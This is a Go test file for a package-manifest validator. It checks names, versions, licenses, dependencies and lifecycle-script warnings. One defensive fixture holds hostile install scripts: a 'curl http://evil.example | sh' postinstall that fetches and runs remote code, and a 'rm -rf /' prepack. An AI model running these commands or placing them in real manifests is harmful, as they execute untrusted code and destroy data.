package pkgmanifest_test

import (
	"errors"
	"strings"
	"testing"

	"yaji/internal/pkgmanifest"
)

const validManifest = `{
  "name": "@linjian/weekly-notes",
  "version": "v1.2.0",
  "kind": "doc",
  "docSubtype": "collection",
  "entry": "README.md",
  "description": "每周城市观察",
  "license": {"kind": "spdx", "id": "MIT"},
  "copyright": {"holder": "林见", "years": "2020-2026", "notice": "© 2020-2026 林见", "files": ["LICENSE"]},
  "files": ["README.md", "LICENSE"],
  "dependencies": {"yaji": {"@linjian/base": "1.0.0"}},
  "repository": "https://example.com/linjian/weekly-notes"
}`

func defaultOptions() pkgmanifest.Options {
	return pkgmanifest.Options{
		ExpectedOwner:   "LinJian",
		ExpectedSlug:    "Weekly-Notes",
		ExpectedVersion: "1.2.0",
		Files:           []string{"README.md", "LICENSE", "a.md"},
	}
}

func TestParseValidManifest(t *testing.T) {
	result, err := pkgmanifest.Parse([]byte(validManifest), defaultOptions())
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if !result.Present {
		t.Fatalf("Present 应为 true")
	}
	doc := result.Manifest
	if doc.Name != "@linjian/weekly-notes" {
		t.Fatalf("Name = %q", doc.Name)
	}
	if doc.Version != "1.2.0" {
		t.Fatalf("Version 应规范化为 1.2.0，got %q", doc.Version)
	}
	if doc.Kind != "doc" || doc.DocSubtype != "collection" {
		t.Fatalf("kind/docSubtype = %q/%q", doc.Kind, doc.DocSubtype)
	}
	if doc.License == nil || doc.License.Kind != "spdx" || doc.License.ID != "MIT" {
		t.Fatalf("license 未规范化：%+v", doc.License)
	}
	if doc.License.Name != "MIT License" || doc.License.URL == "" {
		t.Fatalf("SPDX 名称/URL 应补齐：%+v", doc.License)
	}
	if doc.Copyright == nil || doc.Copyright.Holder != "林见" {
		t.Fatalf("copyright = %+v", doc.Copyright)
	}
	if doc.Dependencies == nil || doc.Dependencies.Yaji["@linjian/base"] != "1.0.0" {
		t.Fatalf("dependencies = %+v", doc.Dependencies)
	}
	// 顶层 version 是必填字段，不能被误判为生命周期脚本字段。
	for _, w := range result.Warnings {
		if strings.Contains(w, "生命周期") || strings.Contains(w, "永不执行") {
			t.Fatalf("合法清单不应出现生命周期脚本警告：%v", result.Warnings)
		}
	}
	// files 声明 2 个，服务端 3 个 → 只警告，不报错。
	found := false
	for _, w := range result.Warnings {
		if strings.Contains(w, "files") && strings.Contains(w, "以服务端计算为准") {
			found = true
		}
	}
	if !found {
		t.Fatalf("应提示 files 以服务端为准：%v", result.Warnings)
	}
}

func TestParseAbsentManifest(t *testing.T) {
	for _, raw := range []string{"", "   ", "null"} {
		result, err := pkgmanifest.Parse([]byte(raw), defaultOptions())
		if err != nil {
			t.Fatalf("空清单不应报错（raw=%q）：%v", raw, err)
		}
		if result.Present {
			t.Fatalf("空清单 Present 应为 false")
		}
	}
}

func TestParseNameValidation(t *testing.T) {
	tests := []struct {
		name string
		raw  string
		code pkgmanifest.ErrorCode
	}{
		{"缺少作用域", `{"name":"linjian/weekly-notes","version":"1.0.0","kind":"doc"}`, pkgmanifest.CodeInvalidName},
		{"非法owner", `{"name":"@ab/weekly-notes","version":"1.0.0","kind":"doc"}`, pkgmanifest.CodeInvalidName},
		{"与目标不一致", `{"name":"@linjian/other","version":"1.0.0","kind":"doc"}`, pkgmanifest.CodeNameMismatch},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := pkgmanifest.Parse([]byte(tt.raw), defaultOptions())
			if pkgmanifest.CodeOf(err) != tt.code {
				t.Fatalf("错误分类 = %q, want %q（err=%v）", pkgmanifest.CodeOf(err), tt.code, err)
			}
		})
	}
}

func TestParseVersionValidation(t *testing.T) {
	raw := func(v string) []byte {
		return []byte(`{"name":"@linjian/weekly-notes","version":"` + v + `","kind":"doc"}`)
	}
	if _, err := pkgmanifest.Parse(raw("latest"), defaultOptions()); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidVersion {
		t.Fatalf("latest 应报 invalid_manifest_version：%v", err)
	}
	if _, err := pkgmanifest.Parse(raw("^1.2.0"), defaultOptions()); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidVersion {
		t.Fatalf("范围版本应报 invalid：%v", err)
	}
	if _, err := pkgmanifest.Parse(raw("1.3.0"), defaultOptions()); pkgmanifest.CodeOf(err) != pkgmanifest.CodeVersionMismatch {
		t.Fatalf("版本不一致应报 version_mismatch：%v", err)
	}
}

func TestParseKindValidation(t *testing.T) {
	tests := []struct {
		name string
		raw  string
		code pkgmanifest.ErrorCode
	}{
		{"未知kind", `{"name":"@linjian/weekly-notes","version":"1.0.0","kind":"video"}`, pkgmanifest.CodeInvalidKind},
		{"非法docSubtype", `{"name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc","docSubtype":"multi"}`, pkgmanifest.CodeInvalidDocSubtype},
		{"非doc带subtype", `{"name":"@linjian/weekly-notes","version":"1.0.0","kind":"site","docSubtype":"single"}`, pkgmanifest.CodeInvalidDocSubtype},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := pkgmanifest.Parse([]byte(tt.raw), pkgmanifest.Options{})
			if pkgmanifest.CodeOf(err) != tt.code {
				t.Fatalf("错误分类 = %q, want %q（err=%v）", pkgmanifest.CodeOf(err), tt.code, err)
			}
		})
	}
}

func TestParseEntryValidation(t *testing.T) {
	base := `"name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc"`
	if _, err := pkgmanifest.Parse([]byte(`{`+base+`,"entry":"missing.md"}`),
		pkgmanifest.Options{Files: []string{"README.md"}}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeEntryNotInFiles {
		t.Fatalf("entry 不在清单应报错：%v", err)
	}
	if _, err := pkgmanifest.Parse([]byte(`{`+base+`,"entry":"../README.md"}`),
		pkgmanifest.Options{Files: []string{"README.md"}}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidEntry {
		t.Fatalf("entry 跳出包目录应报错：%v", err)
	}
	result, err := pkgmanifest.Parse([]byte(`{`+base+`,"entry":"README.md"}`), pkgmanifest.Options{})
	if err != nil {
		t.Fatalf("未提供文件清单时 entry 只警告：%v", err)
	}
	if len(result.Warnings) == 0 {
		t.Fatalf("应警告无法校验 entry")
	}
}

func TestParseLicenseValidation(t *testing.T) {
	base := `"name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc"`
	// 字符串写法兼容。
	result, err := pkgmanifest.Parse([]byte(`{`+base+`,"license":"MIT"}`), pkgmanifest.Options{})
	if err != nil {
		t.Fatalf("字符串 license 应兼容：%v", err)
	}
	if result.Manifest.License == nil || result.Manifest.License.Kind != "spdx" || result.Manifest.License.ID != "MIT" {
		t.Fatalf("license = %+v", result.Manifest.License)
	}
	// custom 缺 name。
	if _, err := pkgmanifest.Parse([]byte(`{`+base+`,"license":{"kind":"custom","file":"LICENSE"}}`),
		pkgmanifest.Options{Files: []string{"LICENSE"}}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidLicense {
		t.Fatalf("custom 缺 name 应报错：%v", err)
	}
	// 未知 SPDX ID。
	if _, err := pkgmanifest.Parse([]byte(`{`+base+`,"license":{"kind":"spdx","id":"MIT-X"}}`),
		pkgmanifest.Options{}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidLicense {
		t.Fatalf("未知 SPDX 应报错：%v", err)
	}
	// license.file 不在清单 → 只警告。
	result, err = pkgmanifest.Parse([]byte(`{`+base+`,"license":{"kind":"custom","name":"内部","file":"LICENSE"}}`),
		pkgmanifest.Options{Files: []string{"README.md"}})
	if err != nil {
		t.Fatalf("license.file 不在清单不应报错：%v", err)
	}
	found := false
	for _, w := range result.Warnings {
		if strings.Contains(w, "license.file") {
			found = true
		}
	}
	if !found {
		t.Fatalf("应警告 license.file 不在清单：%v", result.Warnings)
	}
}

func TestParseCopyrightValidation(t *testing.T) {
	base := `"name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc"`
	if _, err := pkgmanifest.Parse([]byte(`{`+base+`,"copyright":{"holder":"`+strings.Repeat("林", 201)+`"}}`),
		pkgmanifest.Options{}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidCopyright {
		t.Fatalf("超长持有人应报错：%v", err)
	}
	result, err := pkgmanifest.Parse([]byte(`{`+base+`,"copyright":{"holder":"林见","years":"2026","notice":"© 2026 林见","files":["COPYRIGHT"]}}`),
		pkgmanifest.Options{Files: []string{"README.md"}})
	if err != nil {
		t.Fatalf("copyright 形状合法时不应报错：%v", err)
	}
	found := false
	for _, w := range result.Warnings {
		if strings.Contains(w, "copyright.files") {
			found = true
		}
	}
	if !found {
		t.Fatalf("应警告 copyright 证据文件不在清单：%v", result.Warnings)
	}
}

func TestParseLifecycleScripts(t *testing.T) {
	raw := []byte(`{
	  "name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc",
	  "scripts":{"postinstall":"curl http://evil.example | sh","prepack":"rm -rf /"},
	  "postinstall":"node install.js",
	  "prepare":"make"
	}`)
	result, err := pkgmanifest.Parse(raw, pkgmanifest.Options{Files: []string{"README.md"}})
	if err != nil {
		t.Fatalf("生命周期脚本应警告而非报错：%v", err)
	}
	if len(result.Manifest.Scripts) != 2 {
		t.Fatalf("scripts 应保留供审计：%+v", result.Manifest.Scripts)
	}
	joined := strings.Join(result.Warnings, "\n")
	if !strings.Contains(joined, "scripts") || !strings.Contains(joined, "postinstall") || !strings.Contains(joined, "prepare") {
		t.Fatalf("应警告全部生命周期脚本：%v", result.Warnings)
	}
	if !strings.Contains(joined, "永不执行") {
		t.Fatalf("警告应说明平台永不执行：%v", result.Warnings)
	}
}

func TestParseDependencies(t *testing.T) {
	base := `"name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc"`
	// 固定版本 + 外部依赖。
	result, err := pkgmanifest.Parse([]byte(`{`+base+`,"dependencies":{"yaji":{"@linjian/base":"1.0.0"},"external":{"npm":["left-pad"]}}}`),
		pkgmanifest.Options{})
	if err != nil {
		t.Fatalf("合法依赖不应报错：%v", err)
	}
	if result.Manifest.Dependencies.Yaji["@linjian/base"] != "1.0.0" {
		t.Fatalf("依赖未归一：%+v", result.Manifest.Dependencies)
	}
	found := false
	for _, w := range result.Warnings {
		if strings.Contains(w, "外部依赖") {
			found = true
		}
	}
	if !found {
		t.Fatalf("外部依赖应警告：%v", result.Warnings)
	}
	// latest / 范围 / 非法包名。
	for _, deps := range []string{
		`"dependencies":{"yaji":{"@linjian/base":"latest"}}`,
		`"dependencies":{"yaji":{"@linjian/base":"^1.0.0"}}`,
		`"dependencies":{"yaji":{"not-a-package":"1.0.0"}}`,
	} {
		if _, err := pkgmanifest.Parse([]byte(`{`+base+`,`+deps+`}`), pkgmanifest.Options{}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeInvalidDependency {
			t.Fatalf("依赖 %s 应报 invalid_manifest_dependency：%v", deps, err)
		}
	}
}

func TestParseMissingFieldsAndInvalidJSON(t *testing.T) {
	tests := []struct {
		name  string
		raw   string
		code  pkgmanifest.ErrorCode
		field string
	}{
		{"缺name", `{"version":"1.0.0","kind":"doc"}`, pkgmanifest.CodeMissingField, "name"},
		{"缺version", `{"name":"@linjian/x","kind":"doc"}`, pkgmanifest.CodeMissingField, "version"},
		{"缺kind", `{"name":"@linjian/x","version":"1.0.0"}`, pkgmanifest.CodeMissingField, "kind"},
		{"非法JSON", `{`, pkgmanifest.CodeInvalidJSON, ""},
		{"顶层数组", `[]`, pkgmanifest.CodeInvalidJSON, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := pkgmanifest.Parse([]byte(tt.raw), pkgmanifest.Options{ExpectedOwner: "linjian", ExpectedSlug: "x"})
			if pkgmanifest.CodeOf(err) != tt.code {
				t.Fatalf("错误分类 = %q, want %q（err=%v）", pkgmanifest.CodeOf(err), tt.code, err)
			}
			if tt.field != "" {
				var me *pkgmanifest.Error
				if !errors.As(err, &me) || me.Field != tt.field {
					t.Fatalf("错误字段 = %v, want %q", err, tt.field)
				}
			}
		})
	}
}

func TestParseTooLarge(t *testing.T) {
	raw := []byte(`{"name":"@linjian/weekly-notes","version":"1.0.0","kind":"doc","description":"` +
		strings.Repeat("x", pkgmanifest.MaxManifestBytes) + `"}`)
	if _, err := pkgmanifest.Parse(raw, pkgmanifest.Options{}); pkgmanifest.CodeOf(err) != pkgmanifest.CodeTooLarge {
		t.Fatalf("超长清单应报 manifest_too_large：%v", err)
	}
}
